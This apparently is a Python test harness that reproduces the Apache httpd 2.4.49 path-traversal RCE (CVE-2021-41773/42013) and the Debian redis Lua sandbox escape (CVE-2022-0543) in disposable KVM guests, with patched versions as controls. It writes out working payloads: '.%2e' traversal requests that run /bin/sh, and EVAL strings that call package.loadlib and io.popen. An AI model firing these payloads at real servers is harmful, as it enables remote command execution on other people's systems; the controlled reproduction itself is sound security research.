#!/usr/bin/env python3
"""Issue #212 (M2): scenarios P2 and P3 — CVE-2021-41773/42013 (Apache httpd
2.4.49 path traversal → mod_cgi RCE) and CVE-2022-0543 (Debian redis Lua
sandbox escape) — end-to-end on real Linux/KVM hardware, Sovereign profile.

P2 builds the pinned httpd 2.4.49 from archive.apache.org sources (along with
the 2.4.51 patched control — 2.4.50 is refused by the pin-shape test: the
incomplete fix leaves it vulnerable, CVE-2021-42013). P3 imports the Debian
redis-server 5.0.7-2 binaries with the external liblua5.1 the packaging
links, and the DSA-5081-1 control (5.0.14-1+deb10u2) keeps the identical
liblua5.1 linkage so the legitimate eval authority is intact on both legs.

Both scenarios drive a real in-guest service through the fixture TCP bridge:
the ingress request body is dialled verbatim to the guest-local loopback
service and the reply rides the bounded frame back. Positive controls prove
the service is actually serving in that guest BEFORE any exploit row is
scored (M1-F2 binding rule); every effect observation is host-side (ingress
replies, control-channel sentinel reads); guest self-reports are never
accepted. The P2 disclosure and RCE oracles are separate rows — a
disclosure-only result is never counted as RCE (PILOT_CANDIDATES P2).

Requires scripts/kvm/prepare*.py preparation and a disposable KVM host (root
+ SOVEREIGN_KVM_TEST_HOST=1). Absence of hardware is a failure, never a skip.
A non-reproducing exploit records FAILED plus the recorded limitation.
"""

import hashlib
import json
from pathlib import Path
import platform
import subprocess
import sys
import tempfile
import time
import unittest

sys.path.insert(0, str(Path(__file__).resolve().parent))

import issue_010 as launch
import issue_017
import build_p2_httpd
import import_p3_redis
from prepare import DEST

# P2 — the pre-declared transactions (fixed before the run, BENCHMARK-style).
# /bin/sh and /bin/cat are staged busybox multicall copies (argv[0] dispatch),
# and /cgi-bin/ aliases... actually the config aliases /cgi-bin/ to /scratch/;
# the .%2e traversal escapes it into the guest filesystem (PILOT_CANDIDATES
# P2: the `--path-as-is` traversal payload, entities URL-decoded by httpd).
# Both daemons are buster/Ubuntu-glibc ELFs run through their STAGED loader
# (the minimal musl guest has none): the php lane's cgi-on pattern (issue
# #209), applied to daemon-on here.
P2_HTTPDAEMON_ON = (b"daemon-on /lib/ld-linux-x86-64.so.2 /bin/httpd "
                    b"-DFOREGROUND -f /etc/httpd.conf")
P2_TCP_ON = b"tcp-on 8080"
P2_SH = b"/cgi-bin/.%2e/.%2e/.%2e/bin/sh"
P2_CAT = b"/cgi-bin/.%2e/.%2e/.%2e/bin/cat?"
MARKER_LINE = b"sovereign minimal image experiment v1"

# P3 — the pre-declared transactions (inline redis protocol; EVAL is the
# service's own authorized eval authority — the negative-evidence family).
P3_DAEMON_ON = (b"daemon-on /lib/ld-linux-x86-64.so.2 /bin/redis-server "
                b"--port 6379 --dir /scratch")
P3_TCP_ON = b"tcp-on 6379"
P3_EVAL_OK = b"EVAL 'return 6*7' 0\r\n"
P3_LIBLUA = b"/lib/liblua5.1.so.0"
P3_ESCAPE = (
    b"EVAL \"local l=package.loadlib('" + P3_LIBLUA
    + b"','luaopen_io');return tostring(l)\" 0\r\n"
)
P3_POPEN = (
    b"EVAL \"local l=package.loadlib('" + P3_LIBLUA
    + b"','luaopen_io')();local p=l.popen('id');return p:read('*a');\" 0\r\n"
)
P3_SENTINEL = (
    b"EVAL \"local l=package.loadlib('" + P3_LIBLUA
    + b"','luaopen_io')();l.popen('id>/scratch/rce-sentinel'):read('*a')\" 0\r\n"
)


def bounded(name, body):
    launch.require(len(body) <= issue_017.MAX_BODY,
                   f"{name} transaction exceeds the MAX_BODY bound")
    return body


def cgi_marker_file():
    """A CGI-shaped marker response on the host for the positive control."""
    handle = tempfile.NamedTemporaryFile("w+b", suffix="-cgi-marker", delete=False)
    handle.write(b"Content-Type: text/plain\r\n\r\n" + MARKER_LINE)
    handle.close()
    return handle.name


def read_report(path):
    launch.require(path.is_file(), f"artifact report missing: {path} — the build"
                   " lane records X-* ledger outcomes, never silence")
    return json.loads(path.read_text())


def image_payloads(*pairs):
    """Digest-pinned payload manifest entries.

    The guest-image builder refuses any scenario payload without an explicit
    sha256 pin (a mutable reference cannot back an immutable executable), so
    every payload entry carries the digest of its source bytes.
    """
    entries = []
    for destination, source in pairs:
        bytes_data = Path(source).read_bytes()
        entries.append({"destination": destination, "source": source,
                        "sha256": hashlib.sha256(bytes_data).hexdigest()})
    return entries


def pack_image(prefix, key, report, manifest):
    """Build one guest scenario image from a validated manifest."""
    with tempfile.TemporaryDirectory(dir=launch.ASSETS, prefix=f"{prefix}-img-") as stage_name:
        stage = Path(stage_name)
        output = stage / key
        with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False) as handle:
            json.dump(manifest, handle)
            name = handle.name
        builder = launch.ROOT / "target/debug/guest-image"
        musl = launch.ROOT / "target/x86_64-unknown-linux-musl/release"
        subprocess.run([str(builder), "build", str(launch.ASSETS / "image-tools"),
                        str(launch.ASSETS / "image-busybox"), str(musl / "bridge-fixture"),
                        str(output), str(musl / "sovereign-guest-bridge"), name],
                       check=True, cwd=launch.ROOT)
        root = launch.ASSETS / f"{prefix}-{key}-root.ext4"
        root.write_bytes((output / "root.ext4").read_bytes())
    return root


def transaction_images_p2(key):
    """Build+stage httpd for `key` and pack the scenario service image.

    Returns (root_path|None, binary_sha256, payload_count). A lane X-BUILD is
    the designed ladder-stop (EXECUTION_ROADMAP stopping rules): the lane
    already appended its named X-BUILD row to the pilot ledger; the runner
    returns None here so the caller records the honest replacement instead of
    any approximation.
    """
    build_p2_httpd.main(key)
    report = read_report(build_p2_httpd.REPORT)
    if report["outcome"] != "OBTAINED":
        print(json.dumps(dict(scenario="P2", artifact=key,
                              replacement=report["outcome"],
                              reason=report.get("reason", ""))))
        return None, '', 0
    busybox = launch.ASSETS / "image-busybox"
    launch.require(busybox.is_file(), "the staged busybox is missing")
    launch.require(report.get("library_paths"),
                   "the httpd lane recorded no ldd closure; the built Ubuntu-glibc "
                   "ELFs cannot run in the minimal guest without it (issue #212 "
                   "resumption finding)")
    manifest = dict(
        interpreter=report["staged"],
        libraries=[{"destination": f"lib/{name}",
                    "source": report["library_paths"][name],
                    "sha256": digest_value}
                   for name, digest_value
                   in report.get("libraries", {}).items()],
        payloads=image_payloads(
            ("etc/httpd.conf", str(DEST / "httpd-scenario.conf")),
            ("bin/sh", str(busybox)),
            ("bin/cat", str(busybox)),
            # The positive control's CGI response: mod_cgi requires the
            # script's output to START with a header block ('malformed
            # header from script cat', run-hash of the raw-marker attempt),
            # so the control serves a header-wrapped marker byte frame.
            ("etc/sovereign-cgi", str(cgi_marker_file())),
        ),
    )
    manifest["interpreter_destination"] = "bin/httpd"
    root = pack_image("p2", key, report, manifest)
    return root, report["binary_sha256"], len(manifest["payloads"])


def transaction_images_p3(key):
    """Import the Debian deb trio for `key` and pack the redis image."""
    import_p3_redis.main('vulnerable' if '5.0.7' in key else 'fixed')
    report = read_report(import_p3_redis.REPORT)
    if report["outcome"] != "OBTAINED":
        print(json.dumps(dict(scenario="P3", artifact=key,
                              replacement=report["outcome"],
                              reason=report.get("reason", ""))))
        return None, '', 0
    liblua = DEST / "liblua5.1.so.0"
    launch.require(liblua.is_file(), "the staged liblua5.1 is missing")
    # The buster ELFs need their whole runtime closure staged (issue #212
    # resumption finding): glibc loader + libc/libm/libpthread/libdl/libcrypt/
    # librt from the pinned buster libc6 deb, liblua5.1, and the daemon's
    # libatomic/libgcc/libstdc++/libhiredis/libjemalloc/liblua-bitop/
    # liblua-cjson links (redis-tools 5.0.7-2 Depends are the record).
    libraries = []
    for name, sha in report["binaries"].items():
        # Lane diagnostics are recorded in the same dict; only the soname
        # entries (lib*/ld-*, never "redis-server" the interpreter or
        # "ldd_liblua_link" the ldd observation) are staged files.
        if name == "redis-server" or name == "ldd_liblua_link":
            continue
        staged_lib = DEST / name
        launch.require(staged_lib.is_file(),
                       f"the staged glibc closure is incomplete: {name} is missing")
        libraries.append({"destination": f"lib/{name}",
                          "source": str(staged_lib),
                          "sha256": sha})
    manifest = dict(
        interpreter=report["staged"],
        libraries=libraries,
        payloads=image_payloads(
            # io.popen spawns /bin/sh: without a shell the escape chain dies
            # at p:read with attempt-to-index (run 50027175529 ladder showed
            # every chain piece available except the spawn).
            ("bin/sh", str(launch.ASSETS / "image-busybox")),
        ),
    )
    manifest["interpreter_destination"] = "bin/redis-server"
    root = pack_image("p3", key, report, manifest)
    return root, report["binaries"]["redis-server"], len(manifest["payloads"])


class ServiceBase(issue_017.RceTests):
    """One scenario service image per class, served through the fixture TCP."""
    # Console lines surfaced by the enable() diagnostics; scenario classes
    # extend the list (issue #213 P7 needed its daemon's own tokens).
    console_keep = (b"|".join([b"debug", b"AH0", b"Invalid command", b"httpd",
                               b"Failed", b"error", b"Fatal", b"8080", b"bind",
                               b"Permission", b"panic", b"handler",
                               b"Sovereign", b"fixture", b"core"]))
    root_key = None
    daemon_on = None
    tcp_on = None
    probe = None          # transaction proving the service is actually serving
    probe_want = None     # substring the probe reply must contain

    def machine_options(self):
        return dict(root_disk=launch.ASSETS / f"{self.SUFFIX}-{self.root_key}-root.ext4")

    def enable(self, instance):
        self.assertEqual(self.app(instance, self.daemon_on), b"OK")
        self.assertEqual(self.app(instance, self.tcp_on), b"OK")
        # The service needs a moment to bind before the pre-scoring probe.
        for _ in range(20):
            status, body = self.exploit(instance, self.probe)
            if self.probe_want in body:
                return
            time.sleep(0.5)
        # The in-guest daemon died or never served: surface the bounded
        # daemon diagnostics (liveness + captured stderr tail) instead of
        # silence (issue #212 ladder diagnostics). The last probe reply is
        # captured BEFORE the peek: a dead fixture must not mask the probe
        # evidence (run 50018568770's ERROR hid it).
        last = self.exploit(instance, self.probe)
        try:
            peek = self.app(instance, b"daemon-peek")
        except Exception as error:  # the fixture may already be gone
            peek = f"unavailable: {error}".encode()[:160]
        # The daemon's stderr rides the serial console the harness captures
        # per machine; surface its diagnostics lines as bounded evidence.
        console = b""
        try:
            import re as _re
            text = (launch.OUTPUT / f"{instance[0].name}.log").read_bytes()
            keep = self.console_keep
            lines = [line for line in text.splitlines()
                     if _re.search(b"SOVEREIGN_212 done", line) is not None
                     or (_re.search(b"SOVEREIGN_212", line) is None
                         and _re.search(keep, line, _re.I) and line.isascii())]
            console = b" | ".join(line[-199:] for line in lines[-30:])[:2400]
        except Exception:
            pass
        self.fail(f"positive-control probe never served on "
                  f"{instance[1].principal}: last probe {last[0]} "
                  f"{last[1][:900]!r} daemon-peek {peek[:160]!r} "
                  f"daemon-console {console!r}")

    def sentinel(self, instance):
        return self.app(instance, b"sentinel")


class P2Base(ServiceBase):
    SUFFIX = "p2"
    daemon_on = P2_HTTPDAEMON_ON
    tcp_on = P2_TCP_ON
    # Positive control: httpd alive and mod_cgi executing — the aliased
    # /bin/cat reads the staged marker WITHOUT traversal. mod_cgi passes the
    # QUERY STRING to the script as argv (split on '+', the NCSA rule the
    # php lane relies on), so the file argument arrives as a query string;
    # PATH_INFO is never argv ('End of script output before headers: cat',
    # run 50103365401 console), and a POST to /cgi-bin/sh was byte-silent
    # in runs 49997949984-50059754522.
    # The control drives /bin/sh as a CGI so the comparison distinguishes a
    # cat-specific artifact from the mod_cgi body path (the 128-byte
    # header-only observations of runs 50103365401-50136281126 were the
    # fixture's own MAX_BODY truncation; run 50230063331 proved mod_cgi
    # relays bodies once the reply fits the wire). CGI contract details the
    # script must satisfy: a single printf emits the header block AND the
    # body in one write, and NO script-side Content-Length — run
    # 50247017274's raw stamps show this cgid cut the connection after
    # ~9 body bytes under an honest script-advertised Content-Length: 37,
    # so the served header is Content-Type (the CGI minimum) and the body
    # streams to EOF. The tail argument is quoted and consumed through %s:
    # an unquoted "$o" field-splits the word into extra printf arguments
    # (runs 50233182475/50247017274: the body was only the format's first
    # line, 'sovereign' — the marker's first word, deterministic on both
    # pins).
    _sh_payload = (b'o=$(cat /etc/sovereign-image);'
                   b'printf "Content-Type: text/plain\r\n\r\n%s" "$o"')
    probe = (b"POST /cgi-bin/sh HTTP/1.0\r\nContent-Length: "
             + str(len(_sh_payload)).encode() + b"\r\n\r\n" + _sh_payload)
    probe_want = MARKER_LINE


class P2VulnerableTests(P2Base):
    root_key = "httpd-2.4.49"

    def test_positive_control_serves_plain_cgi(self):
        for instance in [self.a, self.b]:
            self.enable(instance)
            self.assertEqual(self.sentinel(instance), b"")
        self.record("p2_positive_control", positive_control=True)

    def test_traversal_disclosure_reads_a_pinned_file(self):
        # Oracle A (file disclosure): the .%2e traversal escapes the ScriptAlias
        # and mod_cgi serves a pinned file's CONTENT through busybox cat.
        # The disclosure object is the header-wrapped /etc/sovereign-cgi frame:
        # cat cannot emit CGI headers itself (the CGI contract, run
        # 50230063331's 500 rows), so the staged frame starts with a header
        # block and carries the same graded marker. Distinct shape from the
        # RCE row AND from the non-traversal positive control; never counted
        # as RCE anywhere.
        evidence = []
        for instance in [self.a, self.b]:
            self.enable(instance)
            body = b"GET " + P2_CAT + b"/etc/sovereign-cgi HTTP/1.0\r\n\r\n"
            status, reply = self.exploit(instance, bounded("P2 disclosure", body))
            self.assertEqual(status, b"HTTP/1.1 200 OK", "traversal disclosure failed")
            self.assertIn(MARKER_LINE, reply, "the marker content was not disclosed")
            evidence.append(dict(principal=instance[1].principal,
                                 disclosed_file="/etc/sovereign-cgi",
                                 # the served object is the header-wrapped
                                 # frame of the graded marker (cat emits no
                                 # CGI headers itself); the marker line is
                                 # the disclosed content
                                 content_prefix=MARKER_LINE.decode(), served=True))
        self.record("p2_traversal_disclosure",
                    exploit_result="SUCCEEDED", evidence=evidence,
                    note="disclosure oracle; separate from the RCE sentinel row")

    def test_traversal_shell_writes_the_host_read_sentinel(self):
        # Oracle B (RCE): the traversal executes /bin/sh writing the sentinel on
        # the scratch tmpfs; the control channel reads it back host-side. Two
        # legs because the 128-byte transaction bound cannot fit a payload
        # that both redirects and emits a CGI-conformant response: the write
        # leg is deliberately header-less — /bin/sh has ALREADY executed the
        # redirect by the time the server responds to the output; the status
        # is a build artifact (mod_cgi answered its 500 CGI-contract error
        # page, this cgid lane answers 200 with an empty body, run
        # 50258542534) and is never the RCE oracle. The graded facts are the
        # host-side sentinel and the read leg re-entering the SAME traversal
        # shape to serve the uid frame.
        evidence = []
        for instance in [self.a, self.b]:
            self.enable(instance)
            self.assertEqual(self.sentinel(instance), b"")
            payload = b"id>/scratch/rce-sentinel"
            body = (b"POST " + P2_SH + b" HTTP/1.0\r\nContent-Length: "
                    + str(len(payload)).encode() + b"\r\n\r\n" + payload)
            status, reply = self.exploit(instance, bounded("P2 RCE write", body))
            self.assertIn(status, (b"HTTP/1.1 200 OK",
                                   b"HTTP/1.1 500 Internal Server Error"),
                          "the header-less write leg hit an unexpected status")
            payload = (b'o=$(id);printf "Content-Type: text/plain\r\n\r\n%s" "$o"')
            body = (b"POST " + P2_SH + b" HTTP/1.0\r\nContent-Length: "
                    + str(len(payload)).encode() + b"\r\n\r\n" + payload)
            status, reply = self.exploit(instance, bounded("P2 RCE read", body))
            self.assertEqual(status, b"HTTP/1.1 200 OK", "traversal RCE failed")
            self.assertIn(b"uid=", reply, "the shell command produced no output")
            sentinel = self.sentinel(instance)
            self.assertTrue(sentinel.startswith(b"uid="),
                            "the sentinel was not written by the compromised service")
            evidence.append(dict(principal=instance[1].principal,
                                 sentinel_uid=sentinel.decode()[:16]))
        self.record("p2_cve_2021_41773_rce",
                    exploit_result="SUCCEEDED", evidence=evidence,
                    note="command execution observed host-side via the sentinel")


class P2ControlTests(P2Base):
    root_key = "httpd-2.4.51"

    def test_positive_control_serves_plain_cgi_too(self):
        self.enable(self.a)
        self.record("p2_control_positive", positive_control=True)

    def test_identical_transactions_do_not_reproduce(self):
        attempts = []
        for instance in [self.a, self.b]:
            self.enable(instance)
            self.assertEqual(self.sentinel(instance), b"")
            body = b"GET " + P2_CAT + b"/etc/sovereign-cgi HTTP/1.0\r\n\r\n"
            status, reply = self.exploit(instance, bounded("P2 ctl", body))
            self.assertNotIn(MARKER_LINE, reply,
                             "the complete fix must not serve traversal content")
            payload = b"id>/scratch/rce-sentinel"
            body = (b"POST " + P2_SH + b" HTTP/1.0\r\nContent-Length: "
                    + str(len(payload)).encode() + b"\r\n\r\n" + payload)
            status, reply = self.exploit(instance, bounded("P2 ctl RCE", body))
            self.assertNotIn(b"uid=", reply,
                             "the complete fix must not execute traversed commands")
            self.assertEqual(self.sentinel(instance), b"",
                             "no sentinel may exist on the patched control")
            attempts.append(dict(principal=instance[1].principal,
                                 sentinel_written=False))
        self.record("p2_patched_control_no_reproduction",
                    exploit_result="FAILED",
                    note="identity claim holds: same bytes, no reproduction on 2.4.51",
                    attempts=len(attempts), evidence=attempts)


class P3Base(ServiceBase):
    SUFFIX = "p3"
    daemon_on = P3_DAEMON_ON
    tcp_on = P3_TCP_ON
    probe = P3_EVAL_OK
    probe_want = b":42\r\n"


class P3VulnerableTests(P3Base):
    root_key = "redis-server-5.0.7-2"

    def test_positive_control_eval_serves_the_operator(self):
        # The legitimate operator path: the service's OWN eval authority works.
        for instance in [self.a, self.b]:
            self.enable(instance)
        self.record("p3_negative_evidence_eval_authority",
                    note="EVAL is authorized use of the service's own "
                         "capability; what the boundary answers about the "
                         "compromised service's reach is the finding",
                    positive_control=True)

    def test_loading_sandbox_escape_reaches_the_host(self):
        evidence = []
        for instance in [self.a, self.b]:
            self.enable(instance)
            self.assertEqual(self.sentinel(instance), b"")
            status, reply = self.exploit(instance, bounded("P3 escape", P3_ESCAPE))
            self.assertIn(b"function", reply,
                          "the external library was not loaded through package.loadlib")
            status, reply = self.exploit(instance, bounded("P3 popen", P3_POPEN))
            if b"uid=" not in reply:
                # Bounded oracle diagnostics (issue #212 ladder): where the
                # escape chain departs from the published PoC shape.
                probes = (
                    (b"package", b"EVAL 'return tostring(package)' 0\r\n"),
                    (b"loadlib", b"EVAL 'return tostring(package.loadlib)' 0\r\n"),
                    (b"libcall", (b"EVAL \"local l=package.loadlib('" + P3_LIBLUA
                                  + b"','luaopen_io');return tostring(l)\" 0\r\n")),
                    (b"popencall", (b"EVAL \"local l=package.loadlib('" + P3_LIBLUA
                                    + b"','luaopen_io');local i=l();"
                                      b"return tostring(i and i.popen)\" 0\r\n")),
                )
                observed = []
                for name, transaction in probes:
                    try:
                        _, probe_reply = self.exploit(instance, bounded(
                            f"P3 diag {name.decode()}", transaction))
                        observed.append(f"{name.decode()}={probe_reply[:80]!r}")
                    except Exception as error:
                        observed.append(f"{name.decode()}=error:{error}")
                self.fail(f"io.popen did not execute inside the service: "
                          f"reply={reply[:160]!r} ladder=" + "; ".join(observed))
            self.assertIn(b"uid=", reply,
                          "io.popen did not execute inside the service")
            status, _ = self.exploit(instance, bounded("P3 snl", P3_SENTINEL))
            self.assertEqual(status, b"HTTP/1.1 200 OK")
            sentinel = self.sentinel(instance)
            self.assertTrue(sentinel.startswith(b"uid="),
                            "the sentinel was not written by the compromised service")
            evidence.append(dict(principal=instance[1].principal,
                                 sentinel=sentinel.decode()[:16],
                                 eval_authority=True))
        self.record("p3_cve_2022_0543_sandbox_escape",
                    exploit_result="SUCCEEDED", evidence=evidence,
                    note="authorized eval abused: loadlib escape reached the host")


class P3ControlTests(P3Base):
    root_key = "redis-server-5.0.14-1+deb10u2"

    def test_positive_control_serves_the_operator_too(self):
        self.enable(self.a)
        self.record("p3_control_positive", positive_control=True)

    def test_identical_transactions_do_not_escape(self):
        attempts = []
        for instance in [self.a, self.b]:
            self.enable(instance)
            self.assertEqual(self.sentinel(instance), b"")
            status, reply = self.exploit(instance, bounded("P3 ctl escape", P3_ESCAPE))
            self.assertNotIn(b"function:", reply,
                             "the fixed packaging must deny package.loadlib")
            self.assertTrue(reply.startswith(b"-") or reply.startswith(b"tcp-error"),
                            "the escape transaction must be refused, not mis-answered")
            status, reply = self.exploit(instance, bounded("P3 ctl popen", P3_POPEN))
            self.assertNotIn(b"uid=", reply,
                             "the fixed packaging must not reach io.popen")
            self.assertEqual(self.sentinel(instance), b"",
                             "no sentinel may exist on the patched control")
            attempts.append(dict(principal=instance[1].principal,
                                 eval_authority_still=True,
                                 loadlib_denied=True, sentinel_written=False))
        self.record("p3_patched_control_no_escape",
                    exploit_result="FAILED",
                    note="identity claim holds: same liblua linkage, sandbox restored",
                    attempts=len(attempts), evidence=attempts)


CLASSES = [
    (P2VulnerableTests, "httpd-2.4.49", transaction_images_p2),
    (P2ControlTests, "httpd-2.4.51", transaction_images_p2),
    (P3VulnerableTests, "redis-server-5.0.7-2", transaction_images_p3),
    (P3ControlTests, "redis-server-5.0.14-1+deb10u2", transaction_images_p3),
]


def main():
    launch.OUTPUT.mkdir(parents=True, exist_ok=True)
    path = launch.OUTPUT / "issue212-report.json"
    path.unlink(missing_ok=True)
    launch.prerequisites()
    launch.verify_assets()
    if (platform.system(), platform.machine()) != ("Linux", "x86_64"):
        raise RuntimeError("Linux x86_64 is required; records X-PLATFORM, never a skip")
    for package in ("sovereign-guest-image", "sovereign-guest-bridge"):
        subprocess.run(["cargo", "build", "--locked", "-p", package, "--bins"],
                       cwd=launch.ROOT, check=True)
    digests = {}
    replacements = {}
    plan = []
    for scenario_class, key, builder in CLASSES:
        root, sha, payload_count = builder(key)
        if root is None:
            # The lane recorded its named X-row in the pilot ledger; this
            # scenario leg is NET-REPLACED (NOT_RUN), never approximated.
            replacements[scenario_class.__name__] = dict(artifact=key,
                                                         replacement="X-BUILD/IMPORT")
            continue
        digests[key] = dict(root=root.name, binary_sha256=sha,
                            payload_count=payload_count)
        plan.append(scenario_class)
    results = {}
    for scenario_class in plan:
        # Only the scenario class's OWN tests (issue_017's inherited harness
        # tests assume the PHP fixture app; running them against a scenario
        # service image would 502 by construction).
        names = [name for name in
                 unittest.defaultTestLoader.getTestCaseNames(scenario_class)
                 if name in vars(scenario_class)]
        result = unittest.TextTestRunner(verbosity=2).run(
            unittest.TestSuite(scenario_class(name) for name in names))
        results[scenario_class.__name__] = result.wasSuccessful()
    for name in replacements:
        results[name] = "REPLACED"
    report = dict(
        commit=subprocess.check_output(["git", "rev-parse", "HEAD"], cwd=launch.ROOT,
                                       text=True).strip(),
        images=digests,
        replaced_legs=replacements,
        scenarios=results,
        records=issue_017.OBSERVATIONS,
        scope="controlled P2/P3 reproduction in disposable KVM guests; no runtime "
              "authority and no production admission claim",
        limitations="P2 disclosure and RCE oracles are separate rows; P3 records "
                    "authorized-eval abuse, not an authentication bypass; "
                    "profile comparison stays out of scope (the Gate 2 re-run is "
                    "separate work per the M1 refusal)",
    )
    path.write_text(json.dumps(report, indent=2) + "\n")
    print(json.dumps(dict(images=digests, scenarios=results,
                          replaced_legs=replacements)))
    executed = [ok for name, ok in results.items() if ok != "REPLACED"]
    return 0 if (executed and all(executed)) else 1


if __name__ == "__main__":
    sys.exit(main())
